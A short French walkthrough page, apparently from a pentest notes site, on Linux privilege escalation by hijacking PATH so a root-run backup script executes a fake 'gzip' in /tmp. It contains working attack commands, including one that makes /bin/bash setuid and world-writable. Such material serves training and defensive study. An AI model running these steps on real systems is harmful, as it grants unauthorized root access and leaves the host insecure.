---
icon: route
---

# Détournement du PATH (gzip) - Élévation de privilèges Linux

### **Détournement du PATH (gzip)**

Nous listons les permissions sudo :

```bash
sudo -l
```

Nous trouvons un script exécutable en tant que root utilisant `gzip` sans chemin absolu.

<figure><img src="../../.gitbook/assets/image (667).png" alt=""><figcaption></figcaption></figure>

#### **Création d'un binaire malveillant**

Nous créons un fichier `gzip` malveillant dans `/tmp/` :

```bash
chmod 4777 /bin/bash
```

Nous modifions la variable `PATH` pour prioriser `/tmp/` :

```bash
export PATH=/tmp/:$PATH
```

<figure><img src="../../.gitbook/assets/image (668).png" alt=""><figcaption></figcaption></figure>

Nous exécutons le script en tant que root :

```bash
sudo /opt/scripts/access_backup.sh
```

<figure><img src="../../.gitbook/assets/image (669).png" alt=""><figcaption></figcaption></figure>
